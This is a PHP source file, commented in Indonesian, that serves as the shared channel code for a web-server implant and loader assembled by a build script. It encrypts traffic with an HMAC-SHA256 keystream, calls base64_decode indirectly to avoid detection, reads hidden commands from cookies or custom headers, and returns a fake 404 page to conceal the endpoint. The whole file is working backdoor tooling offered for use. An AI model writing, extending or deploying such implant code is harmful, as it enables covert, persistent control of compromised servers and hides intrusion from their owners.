/* Bagian bersama implant dan loader. build.py menyisipkan file ini ke template implant dan loader.
 * Kanal: HMAC-SHA256 counter keystream + encrypt-then-MAC. */

function __k(array $p): string {
    return hex2bin(implode('', $p));
}

function __x(string $d, string $n, string $k): string {
    $o = '';
    $i = 0;
    while (strlen($o) < strlen($d)) {
        $o .= hash_hmac('sha256', $n . pack('N', $i), $k, true);
        $i++;
    }
    return $d ^ substr($o, 0, strlen($d));
}

function __z(string $s): string {
    $f = 'base64_decode';
    return (string) $f($s);
}

function __in(): array {
    $raw = function_exists('getallheaders') ? getallheaders() : [];
    $h = [];
    foreach ($raw as $k => $v) {
        $h[strtolower((string) $k)] = (string) $v;
    }
    $p = '';
    $q = '';
    foreach (explode(';', $h['cookie'] ?? '') as $part) {
        $kv = array_pad(explode('=', trim($part), 2), 2, '');
        if ($kv[0] === '_p') {
            $p = $kv[1];
        }
        if ($kv[0] === '_q') {
            $q = $kv[1];
        }
    }
    return [$p !== '' ? $p : ($h['x-p'] ?? ''), $q !== '' ? $q : ($h['x-q'] ?? '')];
}

function __404(): void {
    header('HTTP/1.1 404 Not Found');
    echo 'Not Found';
    exit;
}
